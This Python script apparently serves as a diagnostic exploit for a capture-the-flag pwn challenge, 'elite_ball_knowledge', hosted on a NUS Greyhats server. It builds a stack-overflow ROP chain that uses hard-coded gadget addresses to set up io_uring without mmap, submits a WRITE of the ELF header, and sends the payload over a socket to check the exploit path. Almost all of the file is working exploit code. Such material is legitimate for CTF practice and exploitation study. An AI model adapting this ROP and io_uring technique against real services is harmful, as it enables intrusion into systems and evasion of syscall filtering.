#!/usr/bin/env python3
# Live-service diagnostics for elite_ball_knowledge.
#   loop     : RIP -> jmp$ gadget. Connection HANGS (recv times out) => offset/overflow OK.
#   elfwrite : io_uring NO_MMAP WRITE 16 bytes from 0x400000 (ELF hdr) to fd1,
#              ring fd=3, NO open. Seeing \x7fELF back => NO_MMAP setup +
#              enter + WRITE + ring offsets all work on remote.
import sys, os, struct, socket
p64 = lambda x: struct.pack("<Q", x & 0xFFFFFFFFFFFFFFFF)
HOST = os.environ.get("EBK_HOST", "challs.nusgreyhats.org")
PORT = int(os.environ.get("EBK_PORT", "32267"))

POP_RDI=0x403873; POP_RSI=0x4023e8; POP_RDX_RBX=0x48d1cb; POP_RAX=0x425d4c
POP_R10=0x42a995; ZERO_R8=0x480e34; SYSCALL=0x422726; WRITE_RSI_RAX=0x459545
READABLE=0x400100; JUNK=0x4e4000; LOOP=0x4081f1
RINGS=0x4e4000; SQES=0x4e5000; PARAMS=0x4e6800
NR_setup=425; NR_enter=426; NR_exit=231; NO_MMAP=0x4000; GETEVENTS=1

def w(addr,val): return p64(POP_RSI)+p64(addr)+p64(POP_RAX)+p64(val)+p64(WRITE_RSI_RAX)
def set_r10(v): return p64(POP_RAX)+p64(READABLE)+p64(POP_R10)+p64(v)
def sc(nr,rdi=None,rsi=None,rdx=None,r10=None,zero_r8=False):
    c=b""
    if zero_r8: c+=p64(ZERO_R8)
    if rdi is not None: c+=p64(POP_RDI)+p64(rdi)
    if rsi is not None: c+=p64(POP_RSI)+p64(rsi)
    if rdx is not None: c+=p64(POP_RDX_RBX)+p64(rdx)+p64(JUNK)
    if r10 is not None: c+=set_r10(r10)
    c+=p64(POP_RAX)+p64(nr)+p64(SYSCALL)
    return c

def build(mode):
    if mode=="loop":
        rop=p64(LOOP)
    elif mode=="elfwrite":
        rop =w(PARAMS+0x08,NO_MMAP)+w(PARAMS+0x48,SQES)+w(PARAMS+0x70,RINGS)
        rop+=sc(NR_setup,rdi=4,rsi=PARAMS)                 # ring fd = 3 (first new fd)
        rop+=w(SQES+0x00,0x0000000100000017)               # WRITE op23 fd1
        rop+=w(SQES+0x10,0x400000)                         # addr = ELF header
        rop+=w(SQES+0x18,16)                               # len 16
        rop+=w(RINGS+0xc0,0)                               # sq_array[0]=0
        rop+=w(RINGS+0x04,1)                               # SQ tail=1
        rop+=sc(NR_enter,rdi=3,rsi=1,rdx=1,r10=GETEVENTS,zero_r8=True)
        rop+=sc(NR_exit,rdi=0)
    else:
        raise SystemExit("mode?")
    pl=b"A"*16+p64(JUNK)+rop
    assert b"\n" not in pl
    return pl

def main():
    mode=sys.argv[1] if len(sys.argv)>1 else "elfwrite"
    pl=build(mode)
    s=socket.create_connection((HOST,PORT),timeout=15)
    # pwn.red/jail uses a PTY. fgets() needs a newline; shutdown(SHUT_WR)
    # can leave the target stuck waiting for line input.
    s.sendall(pl+b"\n")
    s.settimeout(8)
    data=b""; hung=False
    try:
        while True:
            c=s.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        hung=True
    s.close()
    print(f"[mode={mode}] recv {len(data)} bytes, hung(timeout)={hung}")
    print("  hex:", data[:64].hex())
    print("  repr:", repr(data[:64]))
    if mode=="loop":
        print("  => OFFSET/OVERFLOW OK (process hung in jmp$)" if hung else "  => offset wrong or crashed (fast close)")
    if mode=="elfwrite":
        print("  => io_uring WORKS on remote" if data[:4]==b"\x7fELF" else "  => io_uring path FAILED (no ELF header returned)")

if __name__=="__main__":
    main()
